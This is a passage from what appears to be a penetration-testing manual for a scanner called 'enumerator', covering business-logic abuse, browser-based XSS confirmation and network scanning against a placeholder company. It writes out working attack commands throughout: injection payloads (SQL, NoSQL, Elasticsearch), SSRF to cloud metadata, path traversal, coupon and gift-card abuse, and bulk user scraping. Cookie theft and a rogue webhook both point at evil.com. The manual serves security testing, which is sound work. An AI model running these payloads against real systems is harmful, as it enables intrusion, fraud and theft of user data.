  https://api.examplecorp.com/api/v1/documents/doc_789
```

---

## 7.5 State Manipulation Attacks

### Parameter Pollution

```bash
# Test HPP (HTTP Parameter Pollution)
curl "https://api.examplecorp.com/api/v1/users?role=user&role=admin"
curl -X POST "https://api.examplecorp.com/api/v1/users" \
  -d "role=user&role=admin&email=attacker@evil.com"

# Array injection
curl -X POST "https://api.examplecorp.com/api/v1/orders" \
  -H "Content-Type: application/json" \
  -d '{"items": [{"id": 1}, {"id": 2}], "items": [{"id": 999, "price": 0}]}'
```

### Session/State Confusion

```bash
# 1. Login as user A, get session
TOKEN_A=$(curl -X POST https://api.examplecorp.com/auth/login \
  -d '{"email": "userA@corp.com", "password": "pass"}' | jq -r .token)

# 2. Initiate password reset for user B
curl -X POST https://api.examplecorp.com/auth/password/reset \
  -d '{"email": "userB@corp.com"}'

# 3. Use reset token with user A's session
RESET_TOKEN="reset_token_from_email"
curl -X POST https://api.examplecorp.com/auth/password/confirm \
  -H "Authorization: Bearer $TOKEN_A" \
  -d '{"token": "'$RESET_TOKEN'", "password": "newpass"}'
# If successful: User A changed User B's password
```

### Mass Assignment

```bash
# From Chapter 5 finding
# Test additional fields
curl -X PUT https://api.examplecorp.com/api/v1/profile \
  -H "Authorization: Bearer $TOKEN" \
  -d '{
    "name": "Attacker",
    "email": "attacker@evil.com",
    "role": "admin",           # Hidden field
    "is_active": true,         # Hidden field
    "credit_limit": 999999,    # Hidden field
    "api_key": "custom-key"    # Hidden field
  }'
```

---

## 7.6 Business Constraint Bypass

### Negative Testing

| Constraint | Bypass Test | Expected Block |
|------------|-------------|----------------|
| Quantity > 0 | `quantity: -1` | Reject |
| Price â‰¥ 0 | `price: -100` | Reject |
| Max 10 items | `quantity: 999` | Reject/Cap |
| One coupon/order | Apply 2 coupons | Reject 2nd |
| Unique email | Register duplicate | Reject |
| Password complexity | `password: "123"` | Reject |
| Rate limits | 1000 req/min | Throttle |

### Coupon/Discount Abuse

```bash
# Stack coupons
curl -X POST https://api.examplecorp.com/api/v1/checkout/coupon \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"code": "SAVE10"}'

curl -X POST https://api.examplecorp.com/api/v1/checkout/coupon \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"code": "SAVE20"}'

curl -X POST https://api.examplecorp.com/api/v1/checkout/coupon \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"code": "SAVE50"}'
# Check if all 3 apply (80% off)

# Reuse single-use coupon
for i in {1..10}; do
  curl -X POST https://api.examplecorp.com/api/v1/checkout/coupon \
    -H "Authorization: Bearer $TOKEN" \
    -d '{"code": "ONETIME123"}'
done
```

### Gift Card / Credit Abuse

```bash
# Check gift card balance without auth
curl https://api.examplecorp.com/api/v1/giftcards/GC-12345/balance

# Transfer between accounts
curl -X POST https://api.examplecorp.com/api/v1/giftcards/transfer \
  -H "Authorization: Bearer $TOKEN_A" \
  -d '{"code": "GC-12345", "to_email": "attacker@evil.com"}'

# Race condition on balance check
# (See race condition section)
```

---

## 7.7 Supply Chain Security

### Dependency Analysis

```bash
# Analyze project dependencies
enumerator dependency analyze --target ./app --program 1 --db scanner.db
```

Output:
```
[green]Dependency analysis complete[/green]
  Total dependencies: 247 (direct: 23, transitive: 224)
  
  Vulnerabilities:
    [red]CRITICAL[/red] lodash@4.17.15 - Prototype Pollution (CVE-2021-23337)
    [red]HIGH[/red] axios@0.21.1 - SSRF via redirect (CVE-2021-3749)
    [yellow]MEDIUM[/red] moment@2.29.1 - ReDoS (CVE-2022-23463)
    [yellow]MEDIUM[/red] webpack@4.44.2 - Path traversal (CVE-2021-20074)
  
  License issues:
    GPL-3.0: 3 packages (copyleft risk)
    AGPL-3.0: 1 package (network copyleft)
  
  Supply chain risks:
    - 12 packages from unverified publishers
    - 5 packages with typosquatting names
    - 2 packages with compromised maintainer accounts
```

### NPM/PyPI/Maven Specific Checks

```bash
# NPM audit (if package.json exists)
cd /path/to/app && npm audit --json > npm-audit.json

# PyPI safety check
pip-audit --format json > pypi-audit.json

# Maven OWASP dependency check
mvn org.owasp:dependency-check-maven:check
```

### Malicious Package Detection

```bash
# Check for suspicious patterns in node_modules
find node_modules -name "package.json" -exec jq -r '
  select(.scripts and (.scripts.preinstall or .scripts.postinstall or .scripts.install))
  | "\(.name)@\(.version): \(.scripts.preinstall // .scripts.postinstall // .scripts.install)"
' {} \;

# Check for obfuscated code
find node_modules -name "*.js" -exec grep -l "eval\|Function\|atob\|btoa" {} \; | head -20
```

### Container Image Analysis

```bash
# Scan container image
enumerator container scan --image examplecorp/app:v1.2.3 --program 1 --db scanner.db
```

Output:
```
[green]Container scan complete[/green]
  Base image: node:18-alpine (CVE-2023-XXXX: 2 high)
  Layers: 14
  Packages: 156
  
  Vulnerabilities:
    [red]HIGH[/red] openssl@3.0.8 - CVE-2023-XXXX
    [red]HIGH[/red] zlib@1.2.13 - CVE-2023-XXXX
  
  Secrets found:
    - /app/.env: AWS_SECRET_ACCESS_KEY
    - /app/config/prod.json: DB_PASSWORD
  
  Misconfigurations:
    - Running as root (USER not set)
    - No HEALTHCHECK
    - Exposed port 22 (SSH)
```

---

## 7.8 API Abuse & Logic Flaws

### GraphQL Business Logic

```bash
# Test query complexity bypass
# Normal query cost: 10
# Bypass: alias same field 1000x
curl -X POST https://api.examplecorp.com/graphql \
  -H "Authorization: Bearer $TOKEN" \
  -d '{
    "query": "query { 
      user(id: 1) { 
        a1: orders { id } 
        a2: orders { id } 
        a3: orders { id } 
        ... 
        a1000: orders { id } 
      } 
    }"
  }'
```

### REST API Pagination Abuse

```bash
# Mass data extraction via pagination
for offset in $(seq 0 100 10000); do
  curl "https://api.examplecorp.com/api/v1/users?limit=100&offset=$offset" \
    -H "Authorization: Bearer $TOKEN" >> all_users.json
done
# If no rate limit: full user database extracted
```

### Webhook Abuse

```bash
# Register malicious webhook
curl -X POST https://api.examplecorp.com/api/v1/webhooks \
  -H "Authorization: Bearer $TOKEN" \
  -d '{
    "url": "https://evil.com/webhook",
    "events": ["order.created", "user.updated", "payment.completed"],
    "secret": "attacker-controlled"
  }'

# Test SSRF via webhook
curl -X POST https://api.examplecorp.com/api/v1/webhooks \
  -H "Authorization: Bearer $TOKEN" \
  -d '{
    "url": "http://169.254.169.254/latest/meta-data/",
    "events": ["test"]
  }'
```

---

## 7.9 Feature Misuse

### File Upload Business Logic

```bash
# Upload avatar â†’ use as stored XSS
curl -X POST https://api.examplecorp.com/api/v1/upload/avatar \
  -H "Authorization: Bearer $TOKEN" \
  -F "file=@shell.jpg"  # shell.jpg contains <script>alert(1)</script>

# Check if served with correct Content-Type
curl -I https://cdn.examplecorp.com/uploads/avatar_shell.jpg
# Content-Type: image/jpeg (good) vs text/html (bad)

# Path traversal in filename
curl -X POST https://api.examplecorp.com/api/v1/upload/document \
  -H "Authorization: Bearer $TOKEN" \
  -F "file=@../../etc/passwd"
```

### Export/Import Features

```bash
# Export all data (GDPR)
curl -X POST https://api.examplecorp.com/api/v1/export \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"format": "json", "include": "all"}'

# Import crafted data
curl -X POST https://api.examplecorp.com/api/v1/import \
  -H "Authorization: Bearer $TOKEN" \
  -F "file=@malicious_import.json"
# malicious_import.json: {"users": [{"id": 1, "role": "admin"}]}
```

### Search/Filter Abuse

```bash
# SQL injection in search
curl "https://api.examplecorp.com/api/v1/search?q=test' UNION SELECT password FROM users--"

# NoSQL injection in filter
curl -X POST https://api.examplecorp.com/api/v1/users/filter \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"filter": {"$where": "this.password.match(/admin/)"}}'

# Elasticsearch query DSL injection
curl -X POST https://api.examplecorp.com/api/v1/search \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"query": {"script_script": {"script": "java.lang.Runtime.getRuntime().exec(\"id\")"}}}'
```

---

## 7.10 Complete Business Logic Testing Workflow

```bash
#!/bin/bash
# business_logic_testing.sh

TARGET=https://api.examplecorp.com
PROGRAM=1
DB=scanner.db

echo "[+] Dependency analysis..."
enumerator dependency analyze --target ./app --program $PROGRAM --db $DB

echo "[+] Container scan..."
enumerator container scan --image examplecorp/app:latest --program $PROGRAM --db $DB

echo "[+] API BOLA findings (from Ch 5)..."
enumerator findings list --program $PROGRAM --category api-bola --db $DB

echo "[+] AuthZ findings (from Ch 5)..."
enumerator findings list --program $PROGRAM --category authz --db $DB

echo "[+] Manual workflow testing..."
echo "  - Test step skipping in checkout flow"
echo "  - Test parameter tampering (price, quantity)"
echo "  - Test state confusion (password reset, email change)"
echo "  - Test coupon stacking"
echo "  - Test gift card transfer"
echo "  - Test file upload XSS"
echo "  - Test export/import manipulation"
echo "  - Test search/filter injection"

echo "[+] Race condition testing..."
enumerator tasks create --name "race-checkout" \
  --type race-condition \
  --target $TARGET \
  --program $PROGRAM \
  --config '{"endpoint": "/api/v1/checkout/confirm", "concurrency": 50}' \
  --db $DB

enumerator tasks execute --id race-checkout --db $DB
```

---

## 7.11 Pro Tips & Gotchas

> **âš¡ Pro Tip**: Business logic flaws **require deep app knowledge**. Spend Day 1 mapping workflows.

> **âš¡ Pro Tip**: Race conditions **need high concurrency** (50+). Use `tasks execute` or custom scripts.

> **âš¡ Pro Tip**: Chain findings: **BOLA + IDOR + AuthZ = account takeover**.

> **âš ï¸ Gotcha**: Automated scanners **miss 90% of business logic flaws**. Manual testing essential.

> **âš ï¸ Gotcha**: Supply chain scans **only catch known CVEs**. Check for typosquatting, compromised maintainers.

> **âš ï¸ Gotcha**: Container scans **need the actual production image**, not dev image.

> **âš ï¸ Gotcha**: GraphQL complexity **may be calculated differently** than REST. Test both.

> **ðŸ”— Handoff**: Chapter 11 (Attack Paths) consumes:
> - Workflow bypasses â†’ privilege escalation paths
> - Race conditions â†’ TOCTOU attack chains
> - Supply chain â†’ initial access vectors
> - API abuse â†’ data exfiltration paths
> - Feature misuse â†’ persistence mechanisms


---

# Chapter 8: Browser Automation & Dynamic Analysis

## Phase Overview

- **When**: Day 5-7 - Parallel with business logic testing (Chapter 7)
- **Prerequisites**: Target URLs, auth profiles, understanding of SPA architecture
- **Time**: 30-120 minutes per target
- **Deliverables**:
  - Authenticated crawl with full JS execution
  - DOM XSS confirmed via browser
  - SPA state mapping
  - Screenshot evidence
  - Network capture (HAR) for API mapping

> **ðŸ”— Handoff**: Consumes Chapter 4 (web mapping), Chapter 6 (client-side surface). Feeds Chapter 5 (vuln scanning targets), Chapter 11 (attack paths), Chapter 12 (evidence).

---

## 8.1 Browser Automation Quick Reference

| Task | Command | Use Case |
|------|---------|----------|
| Full browser scan | `browser scan` | Complete dynamic analysis |
| Authenticated crawl | `browser crawl --auth` | SPA behind login |
| DOM XSS confirm | `browser dom-xss` | Verify Chapter 6 findings |
| Screenshot capture | `browser screenshot` | Evidence collection |
| HAR capture | `browser har` | API traffic analysis |
| SPA state map | `browser spa-map` | Client-side routing |
| Form fuzzing | `browser fuzz-forms` | Input validation bypass |
| Auth flow test | `browser auth-flow` | Login/registration/MFA |

---

## 8.2 Full Browser Scan

```bash
enumerator browser scan --target https://app.examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]Browser automation scan complete[/green]
  Target: https://app.examplecorp.com
  Browser: Chromium 120.0.6099.109
  Duration: 4m 23s
  
  Crawl Results:
    Pages visited: 47
    Unique URLs: 156
    Forms found: 23
    AJAX requests: 312
    WebSocket connections: 3
  
  Authentication:
    Login flow: SUCCESS (email/password + MFA)
    Session maintained: YES
    Pages behind auth: 34
  
  Findings:
    DOM XSS confirmed: 3 (via innerHTML sinks)
    CSP bypass: 2 (unsafe-inline + nonce bypass)
    PostMessage handlers: 4 (1 no origin check)
    Sensitive data in DOM: 7 (JWT in localStorage, PII in React props)
    SPA routes: 28 (12 require auth)
    Forms with validation bypass: 5
  
  Artifacts:
    Screenshots: 47 (reports/screenshots/app_examplecorp_com/)
    HAR file: reports/har/app_examplecorp_com.har
    Console logs: reports/logs/app_examplecorp_com_console.log
    Network timeline: reports/timeline/app_examplecorp_com.json
```

---

## 8.3 Authenticated Crawling

### Configure Auth Profile

```bash
# Use auth profile from Chapter 1
enumerator browser crawl --target https://app.examplecorp.com \
  --auth-profile enterprise_sso \
  --program 1 --db scanner.db
```

### Custom Auth Flow

```bash
enumerator browser crawl --target https://app.examplecorp.com \
  --custom-auth '{
    "type": "form",
    "url": "https://app.examplecorp.com/login",
    "selectors": {
      "username": "input[name=email]",
      "password": "input[name=password]",
      "submit": "button[type=submit]"
    },
    "wait_for": ".dashboard-header",
    "mfa": {
      "type": "totp",
      "selector": "input[name=mfa_code]",
      "secret_env": "MFA_SECRET"
    }
  }' \
  --program 1 --db scanner.db
```

### OAuth/SSO Flow

```bash
enumerator browser crawl --target https://app.examplecorp.com \
  --custom-auth '{
    "type": "oauth",
    "provider": "okta",
    "url": "https://examplecorp.okta.com",
    "client_id": "OKTA_CLIENT_ID",
    "redirect_uri": "https://app.examplecorp.com/callback",
    "scope": "openid profile email"
  }' \
  --program 1 --db scanner.db
```

---

## 8.4 DOM XSS Confirmation (Dynamic)

### Why Dynamic Confirmation Matters

Static analysis (Chapter 6) finds **potential** sinks. Browser automation **executes** and confirms exploitability.

### Confirm DOM XSS

```bash
enumerator browser dom-xss --target https://app.examplecorp.com \
  --sources "location.hash,location.search,document.referrer" \
  --sinks "innerHTML,eval,document.write" \
  --program 1 --db scanner.db
```

### Payload Injection & Verification

```bash
# Tool injects payloads and watches for execution
# Example payloads tested:
#   <img src=x onerror=alert(document.domain)>
#   <svg onload=alert(1)>
#   javascript:alert(1)
#   <iframe src=javascript:alert(1)>

# Verification: Checks for:
#   - alert() execution
#   - DOM modification
#   - Network request to attacker domain
#   - Console error from payload
```

### Output

```
[green]Dynamic DOM XSS confirmation[/green]
  Tested: 47 sinks across 23 pages
  Confirmed: 3
  
  CONFIRMED:
    Page: https://app.examplecorp.com/search
    Source: location.search (q parameter)
    Sink: document.getElementById("results").innerHTML = query
    Payload: <img src=x onerror=alert(document.domain)>
    Evidence: screenshot_search_xss.png, HAR entry #234
  
  CONFIRMED:
    Page: https://app.examplecorp.com/dashboard
    Source: location.hash
    Sink: eval(hashParams.callback)
    Payload: #callback=alert(document.domain)
    Evidence: screenshot_dashboard_xss.png
  
  CONFIRMED:
    Page: https://app.examplecorp.com/profile
    Source: postMessage.data
    Sink: document.write(message.html)
    Payload: postMessage({html: "<script>fetch('//evil.com/?c='+document.cookie)</script>"})
    Evidence: screenshot_profile_xss.png
```

---

## 8.5 SPA State Mapping

### Map Client-Side Routes

```bash
enumerator browser spa-map --target https://app.examplecorp.com \
  --program 1 --db scanner.db
```

Output:
```
[green]SPA route mapping complete[/green]
  Framework: React 18.2.0 (detected via __REACT_DEVTOOLS_GLOBAL_HOOK__)
  Router: React Router v6
  
  Routes discovered: 28
  
  Public routes (8):
    /, /login, /register, /forgot-password, /reset-password
    /pricing, /features, /contact
  
  Authenticated routes (20):
    /dashboard, /dashboard/analytics, /dashboard/reports
    /settings, /settings/profile, /settings/security, /settings/billing
    /admin, /admin/users, /admin/audit, /admin/config
    /api-docs, /integrations, /webhooks
    /organizations, /organizations/:id, /organizations/:id/members
  
  Route guards:
    /admin/* â†’ requires role:admin (client-side only!)
    /settings/billing â†’ requires subscription:active (client-side only!)
    /organizations/:id/members â†’ requires org:owner (client-side only!)
  
  [red]CRITICAL[/red] All route guards are CLIENT-SIDE ONLY
    - No server-side authorization on corresponding API endpoints
    - Direct API access bypasses all guards
```

---

## 8.6 Form Fuzzing & Validation Bypass

### Automated Form Testing

```bash
enumerator browser fuzz-forms --target https://app.examplecorp.com \
  --auth-profile enterprise_sso \
  --program 1 --db scanner.db
```

### What Gets Tested

| Field Type | Payloads | Bypass Checks |
|------------|----------|---------------|
| Email | `test@evil.com`, `test+admin@corp.com`, `"test@evil.com"` | Normalization, duplicate |
| Password | `A`.repeat(1000), `ðŸ’£`, `null`, `{"$gt": ""}` | Length, encoding, type confusion |
| Number | `-1`, `0`, `999999999`, `1.5`, `"1"`, `NaN` | Bounds, type |
| File | `shell.php.jpg`, `../../etc/passwd`, `polyglot.gif` | Extension, path, magic bytes |
| Date | `2099-12-31`, `1900-01-01`, `invalid` | Range, format |
| Select | `0`, `-1`, `999`, `<script>`, `constructor.prototype` | Enum, injection |

### Output

```
[green]Form fuzzing complete[/green]
  Forms tested: 23
  Fields tested: 156
  Bypasses found: 7
  
  BYPASSES:
    Form: /settings/profile (email field)
    Payload: "admin@corp.com" (with quotes)
    Result: Email changed to admin@corp.com (account takeover)
    Severity: CRITICAL
    
    Form: /admin/users/create (role select)
    Payload: 999 (not in enum)
    Result: User created with role_id=999 (custom role)
    Severity: HIGH
    
    Form: /upload/avatar (file upload)
    Payload: shell.php.jpg (PHP in JPEG)
    Result: Uploaded, served as PHP
    Severity: CRITICAL
```

---

## 8.7 HAR Capture & API Analysis

### Capture Network Traffic

```bash
enumerator browser har --target https://app.examplecorp.com \
  --auth-profile enterprise_sso \
  --duration 300 \
  --program 1 --db scanner.db
```

### Analyze HAR for API Mapping

```bash
# Extract unique API endpoints from HAR
enumerator browser har-analyze --har reports/har/app_examplecorp_com.har \
  --program 1 --db scanner.db
```

Output:
```
[green]HAR analysis complete[/green]
  Total requests: 1,247
  API requests: 312 (25%)
  Unique API endpoints: 47
  
  NEW endpoints not in static crawl:
    POST /api/v1/internal/debug/toggle
    GET /api/v1/admin/metrics
    POST /api/v1/billing/stripe/webhook
    GET /api/v1/organizations/:id/audit-log
    WS /api/v1/realtime/notifications
  
  Auth patterns:
    Bearer token: 298 requests
    Cookie session: 14 requests
    No auth: 0 (all APIs authenticated)
  
  Sensitive data in responses:
    12 responses with JWT in body
    7 responses with PII (SSN, DOB)
    3 responses with credit card (last4 only)
    1 response with FULL credit card (PCI violation!)
```

---

## 8.8 Screenshot Evidence Collection

### Automated Screenshots

```bash
enumerator browser screenshot --target https://app.examplecorp.com \
  --pages "all" \
  --program 1 --db scanner.db
```

### Targeted Evidence Screenshots

```bash
# Screenshot specific finding
enumerator browser screenshot --target https://app.examplecorp.com/search?q=<img%20src=x%20onerror=alert(1)> \
  --selector "#results" \
  --program 1 --db scanner.db

# Full page screenshot (scrolling)
enumerator browser screenshot --target https://app.examplecorp.com/admin/users \
  --full-page \
  --program 1 --db scanner.db
```

### Evidence Package

```
reports/screenshots/app_examplecorp_com/
â”œâ”€â”€ 01_login.png
â”œâ”€â”€ 02_dashboard.png
â”œâ”€â”€ 03_search_xss_payload.png
â”œâ”€â”€ 04_search_xss_executed.png
â”œâ”€â”€ 05_admin_users_page.png
â”œâ”€â”€ 06_admin_users_page_full.png
â”œâ”€â”€ 07_settings_profile_bypass.png
â”œâ”€â”€ 08_upload_shell.png
â””â”€â”€ metadata.json
```

---

## 8.9 WebSocket & Real-time Analysis

### Capture WebSocket Traffic

```bash
enumerator browser websocket --target https://app.examplecorp.com \
  --auth-profile enterprise_sso \
  --duration 120 \
  --program 1 --db scanner.db
```

Output:
```
[green]WebSocket analysis complete[/green]
  Connections: 3
  
  1. wss://api.examplecorp.com/api/v1/realtime/notifications
     Protocol: Socket.IO v4
     Messages: 47 (clientâ†’server: 12, serverâ†’client: 35)
     Auth: JWT in handshake query
     Events: notification, user:update, org:invite
     
  2. wss://api.examplecorp.com/api/v1/collab/editor
     Protocol: Yjs (CRDT)
     Messages: 234
     Auth: Token in subprotocol
     Data: Document operations (insert/delete)
     
  3. wss://api.examplecorp.com/api/v1/live/metrics
     Protocol: Custom JSON
     Messages: 1,200/sec
     Auth: None after handshake!
     [red]ISSUE[/red] No message authentication - spoofable
```

---

## 8.10 Custom Browser Scripts

### Write Custom Playwright Script

```javascript
// custom_check.js - Check for specific business logic flaw
const { chromium } = require('playwright');

async function checkPromoStacking() {
  const browser = await chromium.launch({ headless: false });
  const context = await browser.newContext();
  const page = await context.newPage();
  
  // Login
  await page.goto('https://app.examplecorp.com/login');
  await page.fill('input[name=email]', 'test@corp.com');
  await page.fill('input[name=password]', 'password');
  await page.click('button[type=submit]');
  await page.waitForSelector('.dashboard-header');
  
  // Go to checkout
  await page.goto('https://app.examplecorp.com/checkout');
  await page.waitForSelector('#cart-total');
  
  // Apply first coupon
  await page.fill('input[name=promo]', 'SAVE10');
  await page.click('button:has-text("Apply")');
  await page.waitForSelector('.promo-applied:has-text("SAVE10")');
  const total1 = await page.textContent('#cart-total');
  
  // Apply second coupon (should fail)
  await page.fill('input[name=promo]', 'SAVE20');
  await page.click('button:has-text("Apply")');
  await page.waitForTimeout(1000);
  const total2 = await page.textContent('#cart-total');
  
  // Apply third coupon
  await page.fill('input[name=promo]', 'SAVE50');
  await page.click('button:has-text("Apply")');
  await page.waitForTimeout(1000);
  const total3 = await page.textContent('#cart-total');
  
  console.log(`Total after SAVE10: ${total1}`);
  console.log(`Total after SAVE20: ${total2}`);
  console.log(`Total after SAVE50: ${total3}`);
  
  if (total3 < total1) {
    console.log('[CRITICAL] Coupon stacking works!');
    await page.screenshot({ path: 'coupon_stacking.png', fullPage: true });
  }
  
  await browser.close();
}

checkPromoStacking();
```

### Run Custom Script

```bash
enumerator browser script --script custom_check.js --program 1 --db scanner.db
```

---

## 8.11 Browser Automation in CI/CD

### Headless CI Pipeline

```yaml
# .github/workflows/browser-scan.yml
name: Browser Security Scan
on:
  schedule:
    - cron: '0 2 * * *'  # Daily 2 AM
  workflow_dispatch:

jobs:
  browser-scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Install Chromium
        run: npx playwright install chromium
      - name: Run scan
        env:
          ENUMERATOR_DB: ${{ secrets.ENUMERATOR_DB }}
          AUTH_PROFILE: ${{ secrets.AUTH_PROFILE }}
        run: |
          enumerator browser scan \
            --target https://staging.examplecorp.com \
            --auth-profile $AUTH_PROFILE \
            --program 1 \
            --db $ENUMERATOR_DB \
            --headless
      - name: Upload artifacts
        uses: actions/upload-artifact@v4
        with:
          name: browser-scan-results
          path: reports/
```

---

## 8.12 Complete Browser Automation Workflow

```bash
#!/bin/bash
# browser_automation.sh

TARGET=https://app.examplecorp.com
PROGRAM=1
DB=scanner.db
AUTH=enterprise_sso

echo "[+] Full browser scan..."
enumerator browser scan --target $TARGET --auth-profile $AUTH --program $PROGRAM --db $DB

echo "[+] SPA route mapping..."
enumerator browser spa-map --target $TARGET --program $PROGRAM --db $DB

echo "[+] DOM XSS confirmation..."
enumerator browser dom-xss --target $TARGET --program $PROGRAM --db $DB

echo "[+] Form fuzzing..."
enumerator browser fuzz-forms --target $TARGET --auth-profile $AUTH --program $PROGRAM --db $DB

echo "[+] HAR capture (5 min)..."
enumerator browser har --target $TARGET --auth-profile $AUTH --duration 300 --program $PROGRAM --db $DB

echo "[+] HAR analysis..."
enumerator browser har-analyze --har reports/har/app_examplecorp_com.har --program $PROGRAM --db $DB

echo "[+] WebSocket analysis..."
enumerator browser websocket --target $TARGET --auth-profile $AUTH --duration 120 --program $PROGRAM --db $DB

echo "[+] Screenshot evidence..."
enumerator browser screenshot --target $TARGET --pages all --program $PROGRAM --db $DB
```

---

## 8.13 Pro Tips & Gotchas

> **âš¡ Pro Tip**: Run browser scans **headless in CI**, headed locally for debugging.

> **âš¡ Pro Tip**: Use `--duration` for HAR/WebSocket to capture async traffic.

> **âš¡ Pro Tip**: SPA route mapping **reveals client-only guards** = instant authz findings.

> **âš ï¸ Gotcha**: Browser automation **is slow** (minutes per target). Plan accordingly.

> **âš ï¸ Gotcha**: Dynamic DOM XSS **requires real browser**. Headless may behave differently.

> **âš ï¸ Gotcha**: Authentication **can be flaky**. Test auth flow manually first.

> **âš ï¸ Gotcha**: Screenshots **are large**. Clean up old runs or use `--pages specific`.

> **âš ï¸ Gotcha**: HAR files **contain secrets** (tokens, cookies). Sanitize before sharing.

> **ðŸ”— Handoff**: Chapter 5 consumes:
> - New API endpoints from HAR â†’ security scanning targets
> - WebSocket endpoints â†’ websocket-security check
> - Authenticated pages â†’ auth/authz checks
> 
> Chapter 11 consumes:
> - SPA routes â†’ attack path nodes
> - Confirmed DOM XSS â†’ exploit chains
> - Form bypasses â†’ business logic flaws
> 
> Chapter 12 consumes:
> - Screenshots â†’ finding evidence
> - HAR â†’ API traffic evidence
> - Console logs â†’ error evidence


---

# Chapter 9: Network & Infrastructure

## Phase Overview

- **When**: Day 6-8 - After web layer assessment (Chapters 4-8)
- **Prerequisites**: IP ranges, CIDR blocks, ASN from passive recon (Chapter 2)
- **Time**: 2-6 hours (depends on network size)
- **Deliverables**:
  - Network map with live hosts
  - Service enumeration with versions
  - Vulnerability scan results
  - Network segmentation analysis
  - Lateral movement paths

> **ðŸ”— Handoff**: Consumes Chapter 2 passive DNS/ASN data. Feeds Chapter 10 (cloud), Chapter 11 (attack paths).

---

## 9.1 Network Scanning Quick Reference

| Task | Command | Scope |
|------|---------|-------|
| Host discovery | `network discover` | CIDR â†’ live hosts |
| Port scan | `network scan` | Hosts â†’ open ports |
| Service enum | `network services` | Ports â†’ service/version |
| OS fingerprint | `network os` | Hosts â†’ OS |
| Vuln scan | `network vuln` | Hosts â†’ CVEs |
| Segmentation | `network segment` | VLAN/firewall analysis |
| SMB/AD enum | `network smb` | Windows domains |
| SNMP enum | `network snmp` | Network devices |

---

## 9.2 Host Discovery

### Discover Live Hosts

```bash
enumerator network discover --target 10.0.0.0/16 --program 1 --db scanner.db
```

Output:
```
[green]Host discovery complete[/green]
  Target: 10.0.0.0/16 (65,536 IPs)
  Method: ARP (local) + ICMP + TCP SYN (top 10 ports)
  Duration: 4m 12s
  
  Live hosts: 247
  
  By subnet:
    10.0.1.0/24 (DMZ): 12 hosts
    10.0.10.0/24 (App): 45 hosts
    10.0.20.0/24 (DB): 8 hosts
    10.0.30.0/24 (Mgmt): 3 hosts
    10.0.100.0/24 (Corp): 179 hosts
  
  Top ports responding:
    80/443: 89 hosts
    22: 67 hosts
    445: 134 hosts
    3389: 45 hosts
    5985/5986: 38 hosts
```

### Aggressive Discovery

```bash
enumerator network discover --target 10.0.0.0/16 \
  --ports "1-65535" \
  --rate 5000 \
  --program 1 --db scanner.db
```

---

## 9.3 Port Scanning

### Full Port Scan

```bash
enumerator network scan --target 10.0.1.0/24 --program 1 --db scanner.db
```

Output:
```
[green]Port scan complete[/green]
  Targets: 12 hosts
  Ports: 1-65535 (TCP), top 1000 (UDP)
  Duration: 8m 34s
  
  Open ports summary:
    10.0.1.5:   22, 80, 443, 8080, 8443
    10.0.1.10:  22, 53, 80, 443
    10.0.1.15:  21, 22, 25, 80, 110, 143, 443, 993, 995
    10.0.1.20:  22, 3306
    10.0.1.25:  22, 5432
    10.0.1.30:  22, 6379
    10.0.1.50:  22, 135, 139, 445, 3389, 5985, 5986
    10.0.1.51:  22, 135, 139, 445, 3389, 5985, 5986
    10.0.1.52:  22, 135, 139, 445, 3389, 5985, 5986
    10.0.1.100: 161, 162 (SNMP)
    10.0.1.101: 161, 162 (SNMP)
    10.0.1.102: 161, 162 (SNMP)
```

### Service Version Detection

```bash
enumerator network services --target 10.0.1.0/24 --program 1 --db scanner.db
```

Output:
```
[green]Service enumeration complete[/green]
  Services identified: 89
  
  10.0.1.5 (Web Server):
    22/tcp:   OpenSSH 8.9p1 Ubuntu 3ubuntu0.1
    80/tcp:   nginx 1.18.0
    443/tcp:  nginx 1.18.0 (SSL/TLS)
    8080/tcp: Apache Tomcat 9.0.65
    8443/tcp: Apache Tomcat 9.0.65 (SSL/TLS)
  
  10.0.1.10 (DNS):
    53/tcp:   ISC BIND 9.18.12
    80/tcp:   nginx 1.18.0 (DNS management UI)
    443/tcp:  nginx 1.18.0
  
  10.0.1.15 (Mail):
    21/tcp:   vsftpd 3.0.3
    22/tcp:   OpenSSH 8.9p1
    25/tcp:   Postfix 3.6.2
    110/tcp:  Dovecot 2.3.16 (POP3)
    143/tcp:  Dovecot 2.3.16 (IMAP)
    443/tcp:  nginx 1.18.0 (Roundcube)
    993/tcp:  Dovecot 2.3.16 (IMAPS)
    995/tcp:  Dovecot 2.3.16 (POP3S)
  
  10.0.1.50-52 (Windows DCs):
    135/tcp:  MSRPC
    139/tcp:  NetBIOS
    445/tcp:  SMB 3.1.1 (Windows Server 2019)
    3389/tcp: RDP (TLS 1.2)
    5985/tcp: WinRM HTTP
    5986/tcp: WinRM HTTPS
```

---

## 9.4 OS Fingerprinting

```bash
enumerator network os --target 10.0.1.0/24 --program 1 --db scanner.db
```

Output:
```
[green]OS fingerprinting complete[/green]
  
  10.0.1.5:   Linux 5.15 (Ubuntu 22.04) - 98% confidence
  10.0.1.10:  Linux 5.15 (Ubuntu 22.04) - 95% confidence
  10.0.1.15:  Linux 5.15 (Ubuntu 22.04) - 97% confidence
  10.0.1.20:  Linux 5.15 (Ubuntu 22.04) - 96% confidence
  10.0.1.25:  Linux 5.15 (Ubuntu 22.04) - 94% confidence
  10.0.1.30:  Linux 5.10 (Alpine) - 92% confidence
  10.0.1.50:  Windows Server 2019 Build 17763 - 99% confidence
  10.0.1.51:  Windows Server 2019 Build 17763 - 99% confidence
  10.0.1.52:  Windows Server 2019 Build 17763 - 99% confidence
  10.0.1.100: Linux 4.19 (VyOS) - 90% confidence
  10.0.1.101: Linux 4.19 (VyOS) - 90% confidence
  10.0.1.102: Linux 4.19 (VyOS) - 90% confidence
```

---

## 9.5 Network Vulnerability Scanning

### Scan for CVEs

```bash
enumerator network vuln --target 10.0.1.0/24 --program 1 --db scanner.db
```

Output:
```
[green]Network vulnerability scan complete[/green]
  Hosts scanned: 12
  Vulnerabilities found: 34
  
  CRITICAL (3):
    10.0.1.5:8080   CVE-2022-22965 (Spring4Shell) - Tomcat 9.0.65
    10.0.1.10:53    CVE-2022-38178 (BIND DoS) - BIND 9.18.12
